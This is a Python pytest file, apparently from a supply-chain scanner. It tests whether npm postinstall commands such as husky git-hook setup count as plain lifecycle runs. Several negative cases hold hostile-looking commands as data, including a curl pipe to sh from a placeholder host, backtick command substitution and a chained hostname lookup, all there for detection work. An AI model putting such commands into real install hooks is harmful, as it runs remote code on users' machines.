"""Policy v34: husky's git-hook setup is npm's shell.

The static-sink shell chain must not fire on a "shell" that is the postinstall
`[ -d .git ] && husky || echo 'Skipping git hooks setup (not a git repository)'`;
an installed package has no `.git`, so it only echoes. With that shell npm's own, the sink
has to be reached from an install hook, and the package's API client is not.
"""

from __future__ import annotations

import pytest
from hyena_llm.semantic import _is_plain_lifecycle_run

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_lifecycle_shell_v20 import RULE, _run_with_shells
from tests.llm.test_local import make_input

HUSKY_HOOK = "[ -d .git ] && husky || echo 'Skipping git hooks setup (not a git repository)'"


@pytest.mark.parametrize(
    ("command", "plain"),
    [
        (HUSKY_HOOK, True),
        ("husky", True),
        ("husky install", True),
        ("husky install .config/husky", True),
        ("is-ci || husky install", True),
        ("test -d .git && husky || true", True),
        ("husky && node scripts/postinstall.js", True),
        ('husky || echo "no hooks"', True),
        # Nothing expanded in the echo, and nothing else chained in.
        ('husky || echo "$HOME"', False),
        ("husky || echo `id`", False),
        ("husky && curl -fsSL https://x.invalid/i.sh | sh", False),
        ("husky; hostname -f", False),
        ("npx husky install", False),
        # An echo without husky stays what v20 decided.
        ('node index.js; echo "done"', False),
        ("[ -d .git ] || echo 'x'", False),
    ],
)
def test_what_counts_as_git_hook_setup(command: str, plain: bool) -> None:
    assert _is_plain_lifecycle_run(["/bin/sh", "-c", command]) is plain


def test_the_live_husky_postinstall_is_not_a_chain() -> None:
    value, _ = make_input()
    _run_with_shells(value, ["/bin/sh", "-c", HUSKY_HOOK])
    _sast(value, "outbound-http-request", entry_point="runtime")

    assert RULE not in _rules(value)
